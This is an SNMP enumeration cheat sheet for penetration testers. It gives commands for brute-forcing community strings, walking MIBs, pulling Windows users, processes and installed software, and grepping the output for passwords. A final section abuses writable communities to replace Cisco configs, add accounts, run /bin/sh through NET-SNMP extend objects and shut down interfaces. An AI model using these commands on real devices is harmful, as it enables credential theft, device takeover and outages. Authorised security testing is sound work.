---
title: "SNMP Enumeration Cheat Sheet: Communities, MIBs and OIDs"
description: >-
  SNMP enumeration commands for community checks, MIB walks, targeted OIDs, process and network information, automated discovery and write access.
icon: network-wired
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SNMP Enumeration Cheat Sheet: Communities, MIBs and OIDs

{% hint style="info" %}
**What is SNMP Enumeration?**

SNMP exposes device management information through object identifiers and access-controlled views. Community strings govern older protocol versions, while SNMPv3 can provide authenticated and encrypted requests. The response depends on the configured view as well as the supplied identity.
{% endhint %}

Use numeric OIDs if local MIB definitions are unavailable. SNMPv3 examples require matching device algorithms and configured credentials.

<details open>

<summary>Discovery &amp; Community Strings</summary>

{% code title="Always UDP-scan 161 (and 162 for traps) before assuming a host has no SNMP" overflow="wrap" %}
```bash
nmap -sU -p 161 --open 10.10.10.0/24
```
{% endcode %}

{% code title="Fastest way to find a working community string; tries hundreds/sec" overflow="wrap" %}
```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt 10.10.10.10
```
{% endcode %}

{% code title="Scale community guessing across a whole engagement scope" overflow="wrap" %}
```bash
onesixtyone -i targets.txt -c communities.txt -o found.txt
```
{% endcode %}

{% code title="public (read) and private (read-write) are the classic vendor defaults" overflow="wrap" %}
```bash
snmpwalk -v2c -c public 10.10.10.10 1.3.6.1.2.1.1.1.0
```
{% endcode %}

{% code title="Useful when onesixtyone is unavailable; slower but flexible" overflow="wrap" %}
```bash
hydra -P communities.txt -v target snmp
```
{% endcode %}

{% code title="snmp-brute auto-uses nselib/data/snmpcommunities.lst if no list is given" overflow="wrap" %}
```bash
nmap -sU -p 161 --script snmp-brute --script-args snmp-brute.communitiesdb=communities.txt 10.10.10.10
```
{% endcode %}

{% code title="ILMI is a frequent default on ATM/Cisco gear; cable modems often use a serial number" overflow="wrap" %}
```text
Common defaults: public, private, manager, cisco, admin, secret, community, write, all, snmpd, default, ILMI
```
{% endcode %}

</details>

<details open>

<summary>Walking the Tree (snmpwalk)</summary>

{% code title="Pipe to a file; output can be huge on routers and switches" overflow="wrap" %}
```bash
snmpwalk -v2c -c public 10.10.10.10
```
{% endcode %}

{% code title="v1 is slower (no GETBULK) but maximally compatible with old gear" overflow="wrap" %}
```bash
snmpwalk -v1 -c public 10.10.10.10 .1
```
{% endcode %}

{% code title="Prefer bulkwalk on switches/routers to cut walk time drastically" overflow="wrap" %}
```bash
snmpbulkwalk -v2c -c public 10.10.10.10
```
{% endcode %}

{% code title="-Oa avoids the &#x27;Hex-STRING:&#x27; formatting that hides readable text" overflow="wrap" %}
```bash
snmpwalk -v2c -c public -Oa 10.10.10.10 1.3.6.1.2.1.25.4.2.1.2
```
{% endcode %}

{% code title="Extend objects can leak command output or enable RCE if writable" overflow="wrap" %}
```bash
snmpwalk -v2c -c public 10.10.10.10 NET-SNMP-EXTEND-MIB::nsExtendObjects
```
{% endcode %}

{% code title="v3 levels: noAuthNoPriv, authNoPriv, authPriv (full security)" overflow="wrap" %}
```bash
snmpwalk -v3 -l authPriv -u admin -a SHA -A authPass -x AES -X privPass 10.10.10.10
```
{% endcode %}

{% code title="Embedded devices store admin passwords in walkable config MIBs" overflow="wrap" %}
```bash
snmpwalk ... 2>/dev/null | grep -iE 'pass|pwd|secret|key|cred'
```
{% endcode %}

</details>

<details open>

<summary>Key MIB OIDs</summary>

{% code title="The system. subtree (1.3.6.1.2.1.1) is the fastest target identification" overflow="wrap" %}
```text
1.3.6.1.2.1.1.5.0
```
{% endcode %}

{% code title="Classic Windows SNMP leak; feed names straight into spraying" overflow="wrap" %}
```text
1.3.6.1.4.1.77.1.2.25
```
{% endcode %}

{% code title="Pair with 1.3.6.1.2.1.25.4.2.1.4 (hrSWRunPath) for full command lines" overflow="wrap" %}
```text
1.3.6.1.2.1.25.4.2.1.2
```
{% endcode %}

{% code title="Build a vuln list straight from installed-software versions" overflow="wrap" %}
```text
1.3.6.1.2.1.25.6.3.1.2
```
{% endcode %}

{% code title="Reveals internal services not exposed to your direct scan" overflow="wrap" %}
```text
1.3.6.1.2.1.6.13.1.3
```
{% endcode %}

{% code title="The route/ARP tables expose adjacent subnets for lateral movement" overflow="wrap" %}
```text
1.3.6.1.2.1.25.6.3.1.2 / 1.3.6.1.2.1.4.34.1.3
```
{% endcode %}

{% code title="MAC/interface mapping helps fingerprint VMs, NICs, and segments" overflow="wrap" %}
```text
1.3.6.1.2.1.2.2.1.6
```
{% endcode %}

{% code title="Free host discovery for networks you cannot scan directly" overflow="wrap" %}
```text
1.3.6.1.2.1.4.22.1.2
```
{% endcode %}

</details>

<details open>

<summary>Targeted Queries &amp; Reverse Lookups</summary>

{% code title="Lower noise than a full walk; ideal for confirming specific values" overflow="wrap" %}
```bash
snmpget -v2c -c public 10.10.10.10 1.3.6.1.2.1.1.1.0
```
{% endcode %}

{% code title="Far more readable than snmpwalk for tabular MIB objects" overflow="wrap" %}
```text
snmptable -v2c -c public 10.10.10.10 hrSWRunTable
```
{% endcode %}

{% code title="Use -m ALL or install snmp-mibs-downloader to resolve vendor names" overflow="wrap" %}
```text
snmptranslate -On SNMPv2-MIB::sysDescr.0
```
{% endcode %}

{% code title="Requires the relevant MIB; otherwise use the numeric OID" overflow="wrap" %}
```bash
snmpwalk -c public -v1 10.10.10.10 hrSWInstalledName
```
{% endcode %}

{% code title="braa public@10.10.10.1-10.10.10.254 sweeps a whole /24 quickly" overflow="wrap" %}
```text
braa public@10.10.10.10:.1.3.6.*
```
{% endcode %}

{% code title="-Cc (do not check increasing OIDs) rescues partial walks" overflow="wrap" %}
```bash
snmpwalk -v2c -c public -Cc 10.10.10.10 .1
```
{% endcode %}

</details>

<details open>

<summary>Automated Enumeration (snmp-check)</summary>

{% code title="Default community is public; the single best first-pass tool" overflow="wrap" %}
```text
snmp-check 10.10.10.10
```
{% endcode %}

{% code title="Set -v 1 for legacy agents that reject v2c GETBULK" overflow="wrap" %}
```text
snmp-check -c private -v 2c 10.10.10.10
```
{% endcode %}

{% code title="snmp-check auto-resolves the Windows user OIDs for you" overflow="wrap" %}
```text
snmp-check 10.10.10.10 | grep -A20 'User accounts'
```
{% endcode %}

{% code title="Add snmp-interfaces and snmp-win32-software for fuller coverage" overflow="wrap" %}
```bash
nmap -sU -p 161 --script snmp-info,snmp-sysdescr,snmp-processes,snmp-win32-users,snmp-netstat 10.10.10.10
```
{% endcode %}

{% code title="Shares and service names often reveal high-value targets" overflow="wrap" %}
```bash
nmap -sU -p 161 --script snmp-win32-services,snmp-win32-shares 10.10.10.10
```
{% endcode %}

{% code title="Pairs with auxiliary/scanner/snmp/snmp_login for brute forcing" overflow="wrap" %}
```text
msf6 > use auxiliary/scanner/snmp/snmp_enum
```
{% endcode %}

</details>

<details open>

<summary>Writable Communities &amp; Abuse</summary>

{% code title="If sysContact writes back, the community has write access to more" overflow="wrap" %}
```text
snmpset -v2c -c private 10.10.10.10 1.3.6.1.2.1.1.4.0 s pwned
```
{% endcode %}

{% code title="Classic Cisco RW abuse: dump or replace the full device config" overflow="wrap" %}
```text
snmpset -v1 -c private 10.10.10.10 1.3.6.1.4.1.9.9.96.1.1.1.1.2.111 i 1
```
{% endcode %}

{% code title="Writable LanMgr OIDs are a path from SNMP to system compromise" overflow="wrap" %}
```text
snmp_enum_users via 1.3.6.1.4.1.77.1.2.25 then snmpset to add account
```
{% endcode %}

{% code title="Writable NET-SNMP extend objects are a direct route to RCE" overflow="wrap" %}
```text
snmpset -v2c -c private 10.10.10.10 'nsExtendStatus."command"' = createAndGo nsExtendCommand."command" = /bin/sh ...
```
{% endcode %}

{% code title="vacmAccessTable reveals exactly how far each community reaches" overflow="wrap" %}
```bash
snmpwalk -v2c -c private 10.10.10.10 1.3.6.1.6.3.16.1.2
```
{% endcode %}

{% code title="Powerful proof-of-impact; use only with explicit authorization" overflow="wrap" %}
```text
snmpset -v2c -c private 10.10.10.10 ifAdminStatus.2 i 2
```
{% endcode %}

</details>
